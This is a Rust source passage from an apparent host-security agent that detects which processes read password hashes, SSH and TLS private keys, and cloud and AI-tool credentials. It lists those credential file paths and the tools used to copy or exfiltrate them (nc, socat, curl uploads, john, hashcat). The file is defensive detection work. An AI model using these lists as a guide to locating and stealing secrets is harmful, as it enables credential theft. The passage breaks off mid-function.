//! Who reads password hashes, private keys and cloud credentials.
//!
//! The programs these files are for read them all the time, and that is
//! nobody's business. `cp`, `cat` or `tar` have no use for them of their own.
//!
//! A file is known by its inode and not by its name: a bind mount, a hard link
//! or a chroot give it another one.

mod joined;
pub(in crate::detect) mod names;

use super::code::{self, Given as Runs};
use super::places::{self, Places};
use super::starts::name_of;
use super::{shown, without_numbers, Memory};
use crate::config::Config;
use crate::detect::procs;
use crate::util::{basename, clip};
use std::collections::{BTreeMap, BTreeSet, HashMap, VecDeque};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tripvex_common::{Finding, ProcInfo, Severity};

pub use joined::{behind, key_of, Behind};

pub const RULE: &str = "cred.read";
/// Files that are watched: in all, in one home, and among the TLS keys.
const MAX_FILES: usize = 4000;
const MAX_IN_HOME: usize = 50;
const MAX_TLS: usize = 400;
/// Entries of a directory that are looked at.
const MAX_ENTRIES: usize = 200;
/// Processes whose reads are kept for a minute.
const MAX_READERS: usize = 1000;
/// Reads by programs that are not known yet, and how long it can take until
/// they are.
const MAX_HELD: usize = 500;
pub const LATEST: Duration = Duration::from_secs(3);

const HASHES: &[&str] = &[
    "/etc/shadow",
    "/etc/shadow-",
    "/etc/gshadow",
    "/etc/gshadow-",
    "/etc/security/opasswd",
    "/etc/master.passwd",
    "/var/backups/shadow.bak",
    "/var/backups/gshadow.bak",
];
const KEYS: &[&str] = &[
    "/etc/kubernetes/admin.conf",
    "/etc/kubernetes/super-admin.conf",
    "/etc/rancher/k3s/k3s.yaml",
    "/etc/rancher/rke2/rke2.yaml",
    "/etc/krb5.keytab",
    "/etc/mysql/debian.cnf",
    "/etc/ssh/ssh_host_rsa_key",
    "/etc/ssh/ssh_host_ecdsa_key",
    "/etc/ssh/ssh_host_ed25519_key",
];
/// (file in a home, what it opens)
const IN_HOMES: &[(&str, &str)] = &[
    (".aws/credentials", "aws"),
    (".config/gcloud/credentials.db", "gcloud"),
    (".config/gcloud/access_tokens.db", "gcloud"),
    (
        ".config/gcloud/application_default_credentials.json",
        "gcloud",
    ),
    (".azure/accessTokens.json", "azure"),
    (".azure/msal_token_cache.json", "azure"),
    (".kube/config", "kubernetes"),
    (".docker/config.json", "docker"),
    (".netrc", "netrc"),
    (".git-credentials", "git"),
    (".config/git/credentials", "git"),
    (".config/gh/hosts.yml", "github"),
    (".pgpass", "postgres"),
    (".my.cnf", "mysql"),
    (".vault-token", "vault"),
    (".terraform.d/credentials.tfrc.json", "terraform"),
    (".npmrc", "npm"),
    (".pypirc", "pypi"),
    (".config/rclone/rclone.conf", "rclone"),
    (".s3cfg", "s3"),
    // The logins of AI tools. One kind: who looks into three of them did one
    // thing.
    (".claude/.credentials.json", "ai"),
    (".config/anthropic/credentials/default.json", "ai"),
    (".codex/auth.json", "ai"),
    (".gemini/oauth_creds.json", "ai"),
    (".gemini/gemini-credentials.json", "ai"),
    (".copilot/config.json", "ai"),
    (".local/share/opencode/auth.json", "ai"),
    (".config/cursor/auth.json", "ai"),
];
/// Files that often hold only settings: what one with a secret in it has.
const WITH_SECRET: &[(&str, &[&str])] = &[
    (".npmrc", &["_authToken", "_password", "_auth"]),
    (
        ".docker/config.json",
        &["\"auth\"", "\"identitytoken\"", "\"registrytoken\""],
    ),
    (".netrc", &["password", "passwd"]),
    // (Only where the system keeps no keys for it.)
    (
        ".copilot/config.json",
        &["gho_", "ghu_", "ghp_", "github_pat_"],
    ),
];

// --------------------------------------------------------------- the files

/// A file that is watched.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Watched {
    /// What it is called in findings.
    pub path: PathBuf,
    /// Where it is, with every link followed.
    pub real: PathBuf,
    /// Device and inode.
    pub id: (u64, u64),
    /// What it opens, for the count of different ones.
    pub kind: &'static str,
}

/// What was found out about a file: size, time of the last change, whether
/// there is a secret in it, and the pass that asked last.
type Looked = (u64, i64, bool, u64);

/// Finds the files that are watched.
#[derive(Default)]
struct Finder {
    looked: HashMap<(u64, u64), Looked>,
    homes: BTreeMap<PathBuf, Vec<Arc<Watched>>>,
    /// The home to go on with, if there was no time for all of them.
    next: usize,
    passes: u64,
}

impl Finder {
    /// Everything of the kind that is there now, the system's own files first,
    /// without the agent's own decoys.
    fn look(
        &mut self,
        homes: &[PathBuf],
        places: &Places,
        decoys: &dyn Fn(&str) -> bool,
    ) -> Vec<Arc<Watched>> {
        self.passes += 1;
        // (There can be thousands of homes, also on a slow file server.)
        let most = Duration::from_millis(if self.passes == 1 { 2000 } else { 250 });
        let root = Path::new("/");
        let mut out: Vec<Arc<Watched>> = Vec::new();
        let mut have = BTreeSet::new();
        let own = HASHES.iter().map(|f| (PathBuf::from(f), "hashes"));
        let own = own.chain(KEYS.iter().map(|f| (PathBuf::from(f), "key")));
        for (path, kind) in own.chain(tls_keys(root, places)) {
            // (Only root decides what these names lead to.)
            let real = places
                .real(root, &path)
                .filter(|_| !decoys_at(decoys, &path));
            let Some((real, m)) = real.and_then(|r| facts(&r).map(|m| (r, m))) else {
                continue;
            };
            if have.insert(m.id) && !decoys_at(decoys, &real) {
                let id = m.id;
                out.push(Arc::new(Watched {
                    path,
                    real,
                    id,
                    kind,
                }));
            }
        }
        self.homes.retain(|h, _| homes.contains(h));
        let share = (MAX_FILES / homes.len().max(1)).clamp(8, MAX_IN_HOME);
        let began = Instant::now();
        let from = if self.next < homes.len() {
            self.next
        } else {
            0
        };
        self.next = 0;
        for i in 0..homes.len() {
            if began.elapsed() > most {
                self.next = (from + i) % homes.len();
                break;
            }
            let h = &homes[(from + i) % homes.len()];
            let found = self.in_home(h, share, places, decoys);
            self.homes.insert(h.clone(), found);
        }
        for f in homes.iter().filter_map(|h| self.homes.get(h)).flatten() {
            if out.len() < MAX_FILES && have.insert(f.id) {
                out.push(f.clone());
            }
        }
        let now = self.passes;
        self.looked.retain(|_, l| l.3 + 10 > now);
        out
    }

    /// The credentials in one home: only files that lie in it, and that belong
    /// to whoever it belongs to. A link to a file that everybody reads would
    /// raise an alarm for every command on the host.
    fn in_home(
        &mut self,
        home: &Path,
        most: usize,
        places: &Places,
        decoys: &dyn Fn(&str) -> bool,
    ) -> Vec<Arc<Watched>> {
        let mut out = Vec::new();
        let Some(base) = places.real(home, home) else {
            return out;
        };
        let Some(owner) = dir_facts(&base) else {
            return out;
        };
        let mut there: BTreeMap<&str, bool> = BTreeMap::new();
        // (name, kind, where it is, if no link has to be followed up to there)
        let mut all: Vec<(PathBuf, &'static str, Option<PathBuf>)> = Vec::new();
        for (f, kind) in IN_HOMES {
            // Most homes have none of these directories.
            let top = f.split('/').next().unwrap_or(f);
            let is = *there
                .entry(top)
                .or_insert_with(|| places::exists(&base.join(top)));
            if is {
                all.push((PathBuf::from(f), kind, None));
            }
        }
        let ssh = places.real(&base, &base.join(".ssh"));
        if let Some(ssh) = ssh.filter(|d| d.starts_with(&base)) {
            let entries = places::list(&ssh).into_iter().flatten().flatten();
            let mut names: Vec<_> = entries.take(MAX_ENTRIES).map(|e| e.file_name()).collect();
            names.sort();
            all.extend(
                names
                    .iter()
                    .map(|n| (Path::new(".ssh").join(n), "key", Some(ssh.join(n)))),
            );
        }
        for (f, kind, at) in all {
            if out.len() >= most {
                break;
            }
            let path = home.join(&f);
            if decoys_at(decoys, &path) {
                continue;
            }
            let there = |p: PathBuf| facts(&p).map(|m| (p, m));
            let real = || places.real(&base, &base.join(&f));
            let found = at.and_then(there).or_else(|| real().and_then(there));
            let Some((real, m)) = found.filter(|(p, _)| p.starts_with(&base)) else {
                continue;
            };
            let dir = || real.parent().and_then(dir_facts);
            let own = m.uid == owner.uid
                || dir().is_some_and(|d| d.uid == m.uid || d.uid == 0 && d.closed)
                // (A second name for one of the system's files.)
                || m.uid == 0 && m.links == 1;
            if !own
                || decoys_at(decoys, &real)
                || out.iter().any(|w: &Arc<Watched>| w.id == m.id)
                || !self.secret(&f, &real, &m)
            {
                continue;
            }
            let id = m.id;
            out.push(Arc::new(Watched {
                path,
                real,
                id,
                kind,
            }));
        }
        out
    }

    /// Is there a secret in this file? Read once, until it changes.
    fn secret(&mut self, name: &Path, real: &Path, m: &Facts) -> bool {
        let words = WITH_SECRET.iter().find(|(f, _)| name == Path::new(f));
        let ssh = name.starts_with(".ssh");
        if words.is_none() && !ssh {
            return true;
        }
        let file = name.file_name().unwrap_or_default().to_string_lossy();
        if ssh && file.starts_with("id_") && !file.ends_with(".pub") {
            return true;
        }
        let before = self.looked.get_mut(&m.id);
        if let Some(l) = before.filter(|l| (l.0, l.1) == (m.size, m.changed)) {
            l.3 = self.passes;
            return l.2;
        }
        const MOST: u64 = 64 * 1024;
        let is = match words {
            _ if ssh => places::read(real, 4096).is_some_and(|t| private_key(&t)),
            // (Not to be read, or too much of it: better watched.)
            Some((_, words)) if m.size <= MOST => places::read(real, MOST).is_none_or(|t| {
                let t = String::from_utf8_lossy(&t);
                words.iter().any(|w| t.contains(w))
            }),
            _ => true,
        };
        if self.looked.len() < 20_000 {
            self.looked
                .insert(m.id, (m.size, m.changed, is, self.passes));
        }
        is
    }
}

fn decoys_at(decoys: &dyn Fn(&str) -> bool, p: &Path) -> bool {
    decoys(&p.to_string_lossy())
}

/// Does this file hold a private key? Its first line says so (or the one
/// after what some tools write in front of it).
fn private_key(text: &[u8]) -> bool {
    let text = String::from_utf8_lossy(text);
    text.starts_with("PuTTY-User-Key-File")
        || text.starts_with("SSH PRIVATE KEY FILE")
        || text
            .lines()
            .any(|l| l.starts_with("-----BEGIN ") && l.contains("PRIVATE KEY-----"))
}

/// The keys of web, mail and other servers, where distributions and Let's
/// Encrypt keep them.
fn tls_keys(root: &Path, places: &Places) -> Vec<(PathBuf, &'static str)> {
    let list = |dir: &Path| -> Vec<PathBuf> {
        if places.real(root, dir).is_none() {
            return Vec::new();
        }
        let entries = std::fs::read_dir(dir).into_iter().flatten().flatten();
        let mut all: Vec<PathBuf> = entries.take(MAX_ENTRIES).map(|e| e.path()).collect();
        all.sort();
        all
    };
    let ends = |p: &PathBuf, with: &[&str]| {
        let p = p.to_string_lossy();
        with.iter().any(|w| p.ends_with(w))
    };
    let mut out = list(&root.join("etc/ssl/private"));
    out.retain(|p| ends(p, &[".key", ".pem"]));
    let private = list(&root.join("etc/pki/tls/private"));
    out.extend(private.into_iter().filter(|p| !ends(p, &[".crt", ".csr"])));
    for site in list(&root.join("etc/letsencrypt/archive")) {
        let mut keys = list(&site);
        keys.retain(|p| {
            let n = p.file_name().unwrap_or_default().to_string_lossy();
            n.starts_with("privkey") && n.ends_with(".pem")
        });
        // One for each renewal: the last ones are in use.
        keys.sort_by_key(|p| (p.as_os_str().len(), p.clone()));
        let old = keys.len().saturating_sub(2);
        out.extend(keys.drain(old..));
        if out.len() >= MAX_TLS {
            break;
        }
    }
    // (As a rule links to those, but some copy their keys there.)
    let live = list(&root.join("etc/letsencrypt/live"));
    let keys = live.into_iter().map(|site| site.join("privkey.pem"));
    out.extend(keys.filter(|k| facts(k).is_some()));
    out.truncate(MAX_TLS);
    out.into_iter().map(|p| (p, "tls")).collect()
}

/// What the file system says about a file.
struct Facts {
    id: (u64, u64),
    uid: u32,
    links: u64,
    size: u64,
    changed: i64,
    /// Nobody but its owner (and root) can write to it.
    closed: bool,
}

#[cfg(unix)]
fn facts_of(m: &std::fs::Metadata) -> Facts {
    use std::os::unix::fs::MetadataExt;
    // (Group `staff` on Debian: its members can become root anyway.)
    let group = m.mode() & 0o020 != 0 && ![0, 50].contains(&m.gid());
    Facts {
        id: (m.dev(), m.ino()),
        uid: m.uid(),
        links: m.nlink(),
        size: m.len(),
        changed: m.ctime(),
        closed: m.mode() & 0o002 == 0 && !group,
    }
}

#[cfg(not(unix))]
fn facts_of(m: &std::fs::Metadata) -> Facts {
    Facts {
        id: (0, 0),
        uid: 0,
        links: 1,
        size: m.len(),
        changed: 0,
        closed: false,
    }
}

/// Only of a regular file, and not of what a link leads to.
fn facts(p: &Path) -> Option<Facts> {
    let m = places::stat(p).ok()?;
    m.is_file().then(|| facts_of(&m))
}

fn dir_facts(p: &Path) -> Option<Facts> {
    let m = places::stat(p).ok()?;
    m.is_dir().then(|| facts_of(&m))
}

/// Which version of a program this is, if nobody but root can change it:
/// neither the file nor a directory above it.
fn version_of(exe: &str) -> Option<String> {
    let p = Path::new(exe);
    if !p.is_absolute() {
        return None;
    }
    // From the top: below a directory of somebody else nothing is looked at.
    let above: Vec<&Path> = p.ancestors().skip(1).collect();
    let safe = |f: &Facts| f.uid == 0 && f.closed;
    if !above
        .iter()
        .rev()
        .all(|d| dir_facts(d).is_some_and(|f| safe(&f)))
    {
        return None;
    }
    let f = facts(p).filter(safe)?;
    Some(format!("{}:{}:{}", f.id.1, f.size, f.changed))
}

// ------------------------------------------------------------ the programs

/// Programs that check or change passwords.
const FOR_HASHES: &[&str] = &[
    "sshd",
    "sshd-session",
    "sshd-auth",
    "login",
    "su",
    "su-rs",
    "sudo",
    "sudo-rs",
    "doas",
    "runuser",
    "passwd",
    "chpasswd",
    "newusers",
    "chage",
    "expiry",
    "gpasswd",
    "vipw",
    "vigr",
    "useradd",
    "userdel",
    "usermod",
    "groupadd",
    "groupdel",
    "groupmod",
    "groupmems",
    "luseradd",
    "lusermod",
    "adduser",
    "deluser",
    "addgroup",
    "delgroup",
    "pwck",
    "grpck",
    "pwconv",
    "pwunconv",
    "grpconv",
    "grpunconv",
    "unix_chkpwd",
    "unix2_chkpwd",
    "pam_extrausers_chkpwd",
    "cron",
    "crond",
    "anacron",
    "atd",
    "at",
    "crontab",
    "systemd",
    "systemd-logind",
    "systemd-sysusers",
    "systemd-user-se",
    "systemd-userwork",
    "systemd-userdbd",
    "systemd-homed",
    "systemd-executor",
    "(systemd)",
    "systemd-firstboot",
    "accounts-daemon",
    "polkitd",
    "polkit-agent-helper-1",
    "gdm",
    "gdm-session-worker",
    "lightdm",
    "sddm",
    "sddm-helper",
    "xdm",
    "kcheckpass",
    "kscreenlocker_greet",
    "vlock",
    "cockpit-session",
    "vsftpd",
    "proftpd",
    "pure-ftpd",
    "dovecot",
    "auth",
    "saslauthd",
    "nscd",
    "nslcd",
    "sssd",
    "sssd_be",
    "sssd_nss",
    "sssd_pam",
    "smbd",
    "winbindd",
    "xrdp-sesman",
    "webmin",
    "miniserv.pl",
    "agetty",
    "mingetty",
    "sulogin",
    "screen",
    "tmux",
    "polkit-auth-he",
    "ppp",
    "pppd",
    "openvpn",
    "authselect",
    "authconfig",
    "pwhistory_helper",
    "opasswd",
    "chfn",
    "chsh",
    "cvtsudoers",
    "dropbear",
    "tinysshd",
    "in.telnetd",
    "telnetd",
    "rlogind",
    "accounts-daemo",
    "restorecon",
    "setfiles",
    "auditd",
    "cloud-init",
    "cockpit-bridge",
    "tcb_chkpwd",
    "unix_update",
];
/// Package managers: they replace these files, or run scripts that ask for a
/// user.
const PACKAGES: &[&str] = &[
    "dpkg",
    "rpm",
    "apt",
    "apt-get",
    "aptitude",
    "unattended-upgrade",
    "unattended-upgrades",
    "dnf",
    "dnf-3",
    "dnf5",
    "dnf5daemon-server",
    "yum",
    "microdnf",
    "tdnf",
    "zypper",
    "zypp-rpm",
    "transactional-update",
    "apk",
    "pacman",
    "packagekitd",
    "rpm-ostree",
    "xbps-install",
    "emerge",
    "opkg",
    "update-passwd",
];
/// Programs that watch over a host, wherever they were installed.
const GUARDS: &[&str] = &[
    "aide",
    "tripwire",
    "ossec-syscheckd",
    "wazuh-syscheckd",
    "samhain",
    "osqueryd",
    "falcon-sensor",
    "mdatp",
    "wdavdaemon",
    "clamd",
    "clamscan",
    "waagent",
    "google_guest_agent",
    "amazon-ssm-agent",
    "qemu-ga",
    "vmtoolsd",
    "oscap",
];
/// Scripts that look through the whole system: it is their `cat`, `grep` or
/// `git` that opens the files.
const AUDITS: &[&str] = &[
    "lynis",
    "rkhunter",
    "chkrootkit",
    "tiger",
    "debsecan",
    "etckeeper",
    "dracut",
];
/// These show nothing of what is in a file.
const CHECKS: &[&str] = &[
    "md5sum",
    "sha1sum",
    "sha224sum",
    "sha256sum",
    "sha384sum",
    "sha512sum",
    "b2sum",
    "cksum",
    "file",
];
/// Programs these credentials are for.
const FOR_KEYS: &[&str] = &[
    "scp",
    "sftp",
    "curl",
    "wget",
    "restic",
    "borg",
    "ssh",
    "aws",
    "gcloud",
    "az",
    "kubectl",
    "helm",
    "docker",
    "terraform",
    "tofu",
    "pulumi",
    "terragrunt",
    "ansible",
    "ansible-playbook",
    "skaffold",
    "tilt",
    "trivy",
    "code",
    "gh",
    "git",
    "sshd",
    "rclone",
    "systemd",
    "podman",
    "buildah",
    "kubelet",
    "k3s",
    "k3s-server",
    "rke2",
    "helmfile",
    "packer",
    "vault",
    "sops",
    "sam",
    "cdk",
];

/// Tools that make and renew certificates, and what they start.
const CERTIFICATES: &[&str] = &[
    "certbot",
    "certbot-auto",
    "letsencrypt",
    "acme.sh",
    "lego",
    "dehydrated",
    "getssl",
    "certmonger",
    "ipa-getcert",
    "ipa-server-certinstall",
    "make-ssl-cert",
    "update-ca-certificates",
    "update-ca-trust",
    "trust",
    "sscg",
    "httpd-ssl-gencerts",
    "certtool",
    "certutil",
    "pk12util",
    "mkcert",
    "step",
    "cfssl",
    "easyrsa",
    "keytool",
];
/// Show, copy, pack or send any file.
const TAKES: &[&str] = &[
    "cp",
    "cat",
    "tac",
    "dd",
    "tee",
    "install",
    "base64",
    "base32",
    "xxd",
    "od",
    "hexdump",
    "hd",
    "strings",
    "scp",
    "sftp",
    "curl",
    "wget",
    "nc",
    "ncat",
    "netcat",
    "nc.openbsd",
    "nc.traditional",
    "socat",
    "openssl",
    "gpg",
    "gpg2",
    "age",
    "john",
    "unshadow",
    "hashcat",
    "mv",
    "rev",
    "split",
    "paste",
    "ln",
    "telnet",
    "ftp",
    "tftp",
    "mail",
    "mutt",
    "xclip",
    "qrencode",
];
/// Those that open nothing but what they are given by name.
const GIVEN: &[&str] = &[
    "cat", "tac", "dd", "base64", "base32", "xxd", "od", "hexdump", "hd", "strings", "rev",
];
/// Pack or compare whole directories: backups.
const SWEEPS: &[&str] = &[
    "tar",
    "bsdtar",
    "rsync",
    "zip",
    "gzip",
    "pigz",
    "bzip2",
    "xz",
    "zstd",
    "lz4",
    "7z",
    "7za",
    "7zz",
    "7zr",
    "rar",
    "cpio",
    "rdiff-backup",
    "duplicity",
    "bacula-fd",
    "bareos-fd",
    "find",
    "restic",
    "borg",
    "borgmatic",
    "kopia",
    "duplicati",
    "duplicati-cli",
    "duplicati-server",
    "duplicacy",
    "veeamagent",
    "veeamservice",
    "veeamjobman",
    "urbackupclientbackend",
    "urbackupclientctl",
    "proxmox-backup-client",
    "dsmc",
    "dsmcad",
    "bpbkar",
    "bpcd",
    "avtar",
    "clbackup",
    "ifind",
    "rsnapshot",
    "backuppc",
    "timeshift",
    "tarsnap",
    "dar",
    "amandad",
    "sendbackup",
    "burp",
    "acronis_mms",
    "aakore",
];
/// Show parts of a file.
const SHOWS: &[&str] = &[
    "file",
    "grep",
    "egrep",
    "fgrep",
    "rg",
    "ag",
    "ack",
    "awk",
    "gawk",
    "mawk",
    "sed",
    "cut",
    "head",
    "tail",
    "less",
    "more",
    "most",
    "bat",
    "vi",
    "vim",
    "vim.basic",
    "vim.tiny",
    "nvim",
    "nano",
    "emacs",
    "ed",
    "view",
    "joe",
    "mcedit",
    "diff",
    "cmp",
    "comm",
    "sort",
    "uniq",
    "wc",
    "tr",
    "jq",
    "yq",
    "getent",
    "column",
    "fold",
    "nl",
    "pr",
    "ls",
    "rgrep",
];
/// Somebody looks at a file, and changes it.
const EDITORS: &[&str] = &[
    "vi",
    "vim",
    "vim.basic",
    "vim.tiny",
    "nvim",
    "nano",
    "emacs",
    "ed",
    "joe",
    "mcedit",
];

/// The system's own directories. A program or script with the name of one of
/// the system's counts for it only there.
const SYSTEM: &[&str] = &[
    "/usr/bin/",
    "/usr/sbin/",
    "/usr/lib/",
    "/usr/lib64/",
    "/usr/lib32/",
    "/usr/libexec/",
    "/usr/share/",
    "/bin/",
    "/sbin/",
    "/lib/",
    "/lib64/",
    "/nix/store/",
    "/gnu/store/",
];
/// And those for programs of other makers.
const INSTALLED: &[&str] = &[
    "/usr/",
    "/bin/",
    "/sbin/",
    "/lib/",
    "/lib64/",
    "/opt/",
    "/snap/",
    "/nix/",
    "/gnu/",
    "/var/ossec/",
];

fn lies_in(path: &str, dirs: &[&str]) -> bool {
    dirs.iter().any(|d| path.starts_with(d)) && !path.contains("/../")
}

/// One program for everything. Without its arguments nobody knows what it was
/// asked to do.
const MANY: &[&str] = &["busybox", "toybox", "coreutils", "uutils"];

/// The program's name; one file can be all of the coreutils
/// (`coreutils --coreutils-prog-shebang=cat /usr/bin/cat ...`).
fn called(p: &ProcInfo) -> String {
    let n = name_of(p);
    match n.strip_prefix("--coreutils-prog") {
        Some(rest) => rest.rsplit('=').next().unwrap_or(rest).to_string(),
        None => n,
    }
}

// ------------------------------------------------------------ interpreters

fn shell(name: &str) -> bool {
    procs::is_shell(name) || ["rbash", "mksh", "ksh93"].contains(&name)
}

fn interprets(name: &str) -> bool {
    shell(name) || code::interpreter(name)
}

/// What an interpreter was told to run. `Nothing`: it is none, or its
/// arguments are not known.
fn runs<'a>(name: &str, cmdline: &'a str) -> Runs<'a> {
    let words: Vec<&str> = cmdline.split_whitespace().collect();
    let Some(first) = words.first() else {
        return Runs::Nothing;
    };
    let applet = ["busybox", "toybox"].contains(&basename(first));
    let args = words.get(1 + usize::from(applet)..).unwrap_or_default();
    if shell(name) {
        return code::shell(args);
    }
    match code::given(name, args) {
        // (Servers written in Python give themselves another title. Anybody
        // can: so it is no path.)
        Some((Runs::Input, _))
            if args.is_empty() && !interprets(&basename(first).to_ascii_lowercase()) =>
        {
            Runs::Script(basename(first))
        }
        given => given.map_or(Runs::Nothing, |(g, _)| g),
    }
}

/// Workers that Python starts for a program of its own look like code that
/// somebody typed.
fn worker(cmdline: &str) -> bool {
    [
        "from multiprocessing.spawn import spawn_main; spawn_main(",
        "from multiprocessing.forkserver import main; main(",
        "from multiprocessing.resource_tracker import main;main(",
    ]
    .iter()
    .filter_map(|c| cmdline.split_once(c))
    .any(|(_, rest)| !rest.contains([';', '"']) && !rest.contains("open"))
}

/// `runs` for this process, below these. What Python and Ansible start for
/// themselves is a script like others, whatever its command line looks like.
fn what_runs<'a>(name: &str, p: &'a ProcInfo, above: &[ProcInfo]) -> Runs<'a> {
    if worker(&p.cmdline) {
        return Runs::Script("multiprocessing");
    }
    let ansible = |a: &ProcInfo| a.cmdline.contains("python") && a.cmdline.ends_with("&& sleep 0");
    match runs(name, &p.cmdline) {
        Runs::Input if above.iter().take(2).any(ansible) => Runs::Script("ansible"),
        given => given,
    }
}

/// The script that a shell or another interpreter runs. (Any program can be
/// called `bash`: it has to be an installed one.)
fn script(p: &ProcInfo) -> Option<&str> {
    match runs(&called(p), &p.cmdline) {
        Runs::Script(s) if p.exe.is_empty() || lies_in(&p.exe, INSTALLED) => Some(s),
        _ => None,
    }
}

/// Is this one of these programs, or an interpreter that runs one of them
/// (`python3 /usr/bin/aws s3 ls`)? One that lies elsewhere gets no pass for
/// its name.
fn is_one_of(p: &ProcInfo, list: &[&str], dirs: &[&str]) -> bool {
    let name = called(p);
    if interprets(&name) {
        let Some(s) = script(p) else {
            return false;
        };
        let n = basename(s);
        let bare = n.trim_end_matches(".py").trim_end_matches(".pl");
        return lies_in(s, dirs) && (list.contains(&n) || list.contains(&bare));
    }
    list.contains(&name.as_str()) && (p.exe.is_empty() || lies_in(&p.exe, dirs))
}

fn renews_certificates(p: &ProcInfo) -> bool {
    is_one_of(p, CERTIFICATES, INSTALLED)
        // (It installs itself into a home.)
        || script(p).is_some_and(|s| s.ends_with("/.acme.sh/acme.sh"))
}

// ------------------------------------------------- what the arguments tell

/// Is this file handed over as something to copy or send, and not as the key
/// to log in, sign or encrypt with (`scp -i ~/.ssh/id_ed25519 ...`)?
fn hands_over(name: &str, cmdline: &str, file: &Path) -> bool {
    let to_use: &[&str] = match name {
        "ssh" | "scp" | "sftp" => &["-i", "-F"],
        "curl" => &[
            "-E",
            "-K",
            "--cert",
            "--key",
            "--cacert",
            "--config",
            "--netrc-file",
            "--proxy-cert",
            "--proxy-key",
        ],
        "wget" => &[
            "--certificate",
            "--private-key",
            "--ca-certificate",
            "--config",
        ],
        "openssl" => &[
            "-key", "-inkey", "-signkey", "-CAkey", "-keyfile", "-sign", "-dkey",
        ],
        _ => &[],
    };
    let words: Vec<&str> = cmdline.split_whitespace().collect();
    if name == "openssl" && words.iter().any(|w| ["-noout", "-pubout"].contains(w)) {
        return false;
    }
    let file = file.file_name().unwrap_or_default().to_string_lossy();
    // (`-F file=@.ssh/id_ed25519;type=text/plain`)
    let names = |w: &str| {
        let w = w.trim_matches(['"', '\'']);
        w.split(';').any(|w| {
            w.strip_suffix(&*file)
                .is_some_and(|w| !w.ends_with(|c: char| c.is_ascii_alphanumeric()) || w == "-i")
        })
    };
    let mut named = false;
    for (i, w) in words.iter().enumerate().skip(1).filter(|(_, w)| names(w)) {
        named = true;
        if name == "curl" && w.contains('@') {
            return true;
        }
        let option = w.split('=').next().unwrap_or(w);
        let glued = |o: &&str| o.len() == 2 && w.starts_with(*o);
        if !to_use.contains(&words[i - 1])
            && !to_use.contains(&option)
            && !to_use.iter().any(glued)
            && !w.contains("IdentityFile")
        {
            return true;
        }
    }
    // (It has `ssh` log in, and opens only what it sends.)
    name == "sftp" && !named
}

/// Programs that others start to look up an account, and that are gone at once.
pub const ACCOUNT_CHECKS: &[&str] = &["unix_chkpwd", "unix2_chkpwd", "pam_extrausers_chkpwd"];

/// Is it one that logs people in or runs their jobs?
pub fn looks_up_accounts(p: &ProcInfo) -> bool {
    is_one_of(p, FOR_HASHES, SYSTEM)
}

/// Can one of these programs be what it started? `sudo` starts any program,
/// also one that opens that file to look like it: then its name is among what
/// `sudo` was told to do. (Somebody's own program can still do it unseen.)
pub fn may_check(p: &ProcInfo) -> bool {
    const FOR_OTHERS: &[&str] = &["sudo", "sudo-rs", "su", "su-rs", "runuser", "doas"];
    let named = || ACCOUNT_CHECKS.iter().any(|c| p.cmdline.contains(c));
    looks_up_accounts(p) && !(is_one_of(p, FOR_OTHERS, SYSTEM) && named())
}

/// Is this what the file is there for?
pub fn meant_for(by: &ProcInfo, file: &Watched) -> bool {
    let is = |list, dirs| is_one_of(by, list, dirs);
    if is(PACKAGES, SYSTEM) || is(GUARDS, INSTALLED) {
        return true;
    }
    if is(CHECKS, SYSTEM) {
        // (`file -f` takes what is in it for names, and prints them.)
        let prints = by.cmdline.split_whitespace().skip(1).any(|w| {
            ["--f", "--ma"].iter().any(|o| w.starts_with(o))
                || w.starts_with('-') && !w.starts_with("--") && w.contains(['f', 'm'])
        });
        return called(by) != "file" || !by.cmdline.is_empty() && !prints;
    }
    if file.kind == "hashes" {
        return is(FOR_HASHES, SYSTEM);
    }
    let name = called(by);
    (is(FOR_KEYS, INSTALLED) || name == "openssl" || file.kind == "tls" && renews_certificates(by))
        && !(TAKES.contains(&name.as_str()) && hands_over(&name, &by.cmdline, &file.path))
}

/// What is known of the program that opened a file, together with what was
/// seen of it as it started.
pub fn together(by: &ProcInfo, started: &ProcInfo) -> ProcInfo {
    let same = by.exe.is_empty() || by.exe == started.exe;
    let is = if by.start == 0 {
        // It was gone before it could be looked at. So it is what this
        // process was last: `su` becomes `cp`.
        let name = called(started);
        let tools = [TAKES, SHOWS, SWEEPS];
        same || tools.iter().any(|l| l.contains(&name.as_str()))
    } else {
        same && by.cmdline.is_empty()
    };
    if !is {
        return by.clone();
    }
    let mut all = started.clone();
    if all.ppid == 0 {
        all.ppid = by.ppid;
    }
    if all.start == 0 {
        all.start = by.start;
    }
    if all.user.is_empty() {
        all.user = by.user.clone();
    }
    all
}

/// Does an argument mean this file? It can be relative to a directory that
/// is not known, or to a home.
fn means(word: &str, file: &Path) -> bool {
    let w = word.trim_matches(['"', '\'', ';', ')']);
    let w = w.trim_start_matches("~/").trim_start_matches("./");
    !w.is_empty() && file.ends_with(w)
}

/// Was the file opened only to write to it? That is told by the descriptor,
/// or else by the arguments.
fn only_writes(name: &str, o: &Opened) -> bool {
    let sh = shell(name);
    if !sh && !TAKES.contains(&name) && !SHOWS.contains(&name) {
        return false;
    }
    if let Some(w) = o.written {
        return w;
    }
    let file = o.file.path.as_path();
    let words: Vec<&str> = o.by.cmdline.split_whitespace().skip(1).collect();
    let just_now = |t: Duration| t < Duration::from_secs(2);
    let changed = o.changed.is_some_and(just_now) && o.file.kind != "hashes";
    if sh {
        let to = |(i, w): (usize, &&str)| {
            w.rsplit_once('>').is_some_and(|(_, to)| {
                let to = if to.is_empty() {
                    words.get(i + 1).copied().unwrap_or_default()
                } else {
                    to
                };
                means(to, file)
            })
        };
        return changed || words.iter().enumerate().any(to);
    }
    match (name, words.split_last()) {
        ("cp" | "install" | "dd" | "tee", _) if o.by.cmdline.is_empty() => changed,
        ("tee", _) => true,
        ("dd", _) => words
            .iter()
            .any(|w| w.strip_prefix("of=").is_some_and(|w| means(w, file))),
        ("cp" | "install", Some((last, from))) => {
            let into = last.ends_with('/') || !means(last, file);
            let n = file.file_name().unwrap_or_default().to_string_lossy();
            !from.iter().any(|w| means(w, file))
                && !from
                    .iter()
                    .any(|w| w.starts_with("-t") || w.starts_with("--target"))
                && (!into
                    || file.parent().is_some_and(|d| means(last, d))
                        && from.iter().any(|w| basename(w) == n))
        }
        _ => false,
    }
}

/// Is one of these files, or the directory for such files, on the command
/// line? If that was gone before it could be read, on the one that started
/// this program (`sudo cat /etc/shadow`).
fn names_one(r: &Reader, files: &[&Arc<Watched>]) -> bool {
    let other = &r.other;
